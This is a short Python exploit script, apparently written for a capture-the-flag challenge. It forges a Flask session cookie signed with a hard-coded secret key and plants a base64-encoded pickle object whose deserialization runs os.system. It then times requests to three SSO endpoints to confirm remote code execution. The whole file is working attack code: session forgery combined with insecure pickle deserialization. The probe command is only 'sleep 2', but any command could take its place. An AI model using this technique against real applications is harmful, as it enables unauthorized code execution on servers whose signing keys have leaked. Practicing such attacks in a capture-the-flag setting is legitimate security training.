import os, base64, pickle, hashlib, time, requests
from flask import Flask
from flask.sessions import SecureCookieSessionInterface
SECRET='ashcombe-sso-client-secret-7f3d9a2c'
app=Flask(__name__); app.secret_key=SECRET
ser=SecureCookieSessionInterface().get_signing_serializer(app)
def make_cookie(session):
    return ser.dumps(session)

class R:
    def __reduce__(self):
        return (os.system, ('sleep 2',))

if __name__=='__main__':
    state='AAAAAAAAAAAAAAAA'
    p=base64.b64encode(pickle.dumps(R())).decode()
    sess={'_permanent':True,'am_sso_csrf_token':state,'am_sso_flow_'+state:{' b':p}}
    c=make_cookie(sess)
    base='https://misc-pickleforge.challenges.bsides.shellmates.club'
    for path in ['/', '/sso/authorize?state='+state, '/login/callback?code=x&state='+state]:
        t=time.time()
        try:
            r=requests.get(base+path, cookies={'session':c}, timeout=20, allow_redirects=False)
            dt=time.time()-t
            print(path, r.status_code, len(r.text), f'{dt:.2f}s', r.headers.get('location'))
        except Exception as e:
            print(path,'ERR',e, f'{time.time()-t:.2f}s')
